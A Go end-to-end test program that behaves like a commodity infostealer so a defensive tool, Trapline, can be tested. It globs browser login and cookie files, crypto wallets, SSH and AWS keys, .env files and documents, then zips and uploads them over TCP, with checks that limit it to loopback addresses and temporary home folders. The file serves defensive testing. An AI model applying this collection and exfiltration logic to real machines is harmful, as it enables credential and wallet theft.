//go:build e2e && darwin

// Command stealer behaves like a commodity infostealer, to test Trapline
// against (#38): it copies browser profiles, wallets, keys and documents into
// a staging folder, zips the folder and uploads the zip.
//
// It is built only for tests and can't be used on anyone: the home folder it
// reads must be a temporary one, unless it runs on one of GitHub's throwaway
// runners, and it connects only to this machine.
//
// Every step leaves an empty file in the steps folder. Their times are the
// record of how far it got, even if it is frozen halfway.
package main

import (
	"archive/zip"
	"context"
	"errors"
	"flag"
	"fmt"
	"io"
	"io/fs"
	"net"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"time"
)

// loot is what it looks for, in this order, relative to the home folder.
// Trapline's decoys imitate the first four kinds.
var loot = []struct {
	step  string
	globs []string
}{
	{"browsers", []string{
		"Library/Application Support/*/{Default,Profile *}/{Login Data,Cookies,Web Data}",
		"Library/Application Support/*/*/{Default,Profile *}/{Login Data,Cookies,Web Data}",
	}},
	{"wallets", []string{
		"Library/Application Support/Exodus/exodus.wallet/*",
		".electrum/wallets/*",
	}},
	{"keys", []string{".ssh/*", ".aws/*"}},
	{"env", []string{"{Developer,Projects,code,src,dev,workspace,repos,git,GitHub}/*/.env"}},
	{"documents", []string{"{Desktop,Documents}/*", "{Desktop,Documents}/*/*"}},
}

type options struct {
	home, staging, steps, addr string
	runner                     bool // on a throwaway GitHub runner
}

func main() {
	var o options
	flag.StringVar(&o.home, "home", "", "the home folder to steal from")
	flag.StringVar(&o.staging, "staging", "", "a new folder for the copies")
	flag.StringVar(&o.steps, "steps", "", "an existing folder that records each step")
	flag.StringVar(&o.addr, "addr", "", "where to upload to, on this machine: 127.0.0.1:port")
	flag.Parse()
	o.runner = os.Getenv("GITHUB_ACTIONS") == "true"
	if err := steal(context.Background(), o); err != nil {
		fmt.Fprintln(os.Stderr, "stealer:", err)
		os.Exit(1)
	}
}

// check refuses everything but a test.
func (o options) check() error {
	addr, err := netip.ParseAddrPort(o.addr)
	if err != nil {
		return fmt.Errorf("where to upload to: %w", err)
	}
	if !addr.Addr().IsLoopback() {
		return fmt.Errorf("%s isn't this machine", o.addr)
	}
	home, err := filepath.EvalSymlinks(o.home)
	if err != nil {
		return fmt.Errorf("the home folder: %w", err)
	}
	if o.runner {
		return nil
	}
	for _, tmp := range []string{os.TempDir(), "/private/tmp"} {
		if tmp, err = filepath.EvalSymlinks(tmp); err == nil && strings.HasPrefix(home, tmp+"/") {
			return nil
		}
	}
	return fmt.Errorf("%s isn't a temporary folder: this program only reads homes made for a test", o.home)
}

func steal(ctx context.Context, o options) error {
	if err := o.check(); err != nil {
		return err
	}
	if err := os.Mkdir(o.staging, 0o700); err != nil {
		return err
	}
	if err := o.step("start"); err != nil {
		return err
	}
	for _, l := range loot {
		for _, g := range l.globs {
			if err := o.collect(l.step, g); err != nil {
				return err
			}
		}
		if err := o.step(l.step); err != nil {
			return err
		}
	}
	if err := o.step("zip-start"); err != nil {
		return err
	}
	archive := o.staging + ".zip"
	if err := pack(archive, o.staging); err != nil {
		return err
	}
	if err := o.step("zip-done"); err != nil {
		return err
	}
	if err := upload(ctx, archive, o.addr); err != nil {
		return err
	}
	return o.step("uploaded")
}

func (o options) step(name string) error {
	return os.WriteFile(filepath.Join(o.steps, name), nil, 0o600)
}

// collect copies what matches glob. Like the real thing, it skips what it
// can't read.
func (o options) collect(kind, glob string) error {
	for _, g := range braces(glob) {
		found, err := filepath.Glob(filepath.Join(o.home, g))
		if err != nil {
			return err
		}
		for _, src := range found {
			if fi, err := os.Stat(src); err != nil || !fi.Mode().IsRegular() {
				continue
			}
			rel, err := filepath.Rel(o.home, src)
			if err != nil {
				return err
			}
			err = copyFile(filepath.Join(o.staging, kind, rel), src)
			if err != nil && !errors.Is(err, fs.ErrPermission) {
				return err
			}
		}
	}
	return nil
}

// braces expands {a,b}, which filepath.Glob doesn't know.
func braces(glob string) []string {
	before, rest, ok := strings.Cut(glob, "{")
	if !ok {
		return []string{glob}
	}
	choices, after, _ := strings.Cut(rest, "}")
	var out []string
	for c := range strings.SplitSeq(choices, ",") {
		out = append(out, braces(before+c+after)...)
	}
	return slices.Clip(out)
}

func copyFile(dst, src string) (err error) {
	in, err := os.Open(src) //nolint:gosec // G304: reading what it finds is its job; check limits where
	if err != nil {
		return err
	}
	defer func() { _ = in.Close() }()
	if err := os.MkdirAll(filepath.Dir(dst), 0o700); err != nil {
		return err
	}
	out, err := os.OpenFile(dst, os.O_CREATE|os.O_EXCL|os.O_WRONLY, 0o600) //nolint:gosec // G304: reading what it finds is its job; check limits where
	if err != nil {
		return err
	}
	defer func() { err = errors.Join(err, out.Close()) }()
	_, err = io.Copy(out, in)
	return err
}

func pack(archive, dir string) (err error) {
	f, err := os.OpenFile(archive, os.O_CREATE|os.O_EXCL|os.O_WRONLY, 0o600) //nolint:gosec // G304: reading what it finds is its job; check limits where
	if err != nil {
		return err
	}
	defer func() { err = errors.Join(err, f.Close()) }()
	z := zip.NewWriter(f)
	if err := z.AddFS(os.DirFS(dir)); err != nil {
		return err
	}
	return z.Close()
}

func upload(ctx context.Context, archive, addr string) (err error) {
	f, err := os.Open(archive) //nolint:gosec // G304: reading what it finds is its job; check limits where
	if err != nil {
		return err
	}
	defer func() { _ = f.Close() }()
	d := net.Dialer{Timeout: 5 * time.Second}
	c, err := d.DialContext(ctx, "tcp", addr)
	if err != nil {
		return err
	}
	defer func() { err = errors.Join(err, c.Close()) }()
	_, err = io.Copy(c, f)
	return err
}
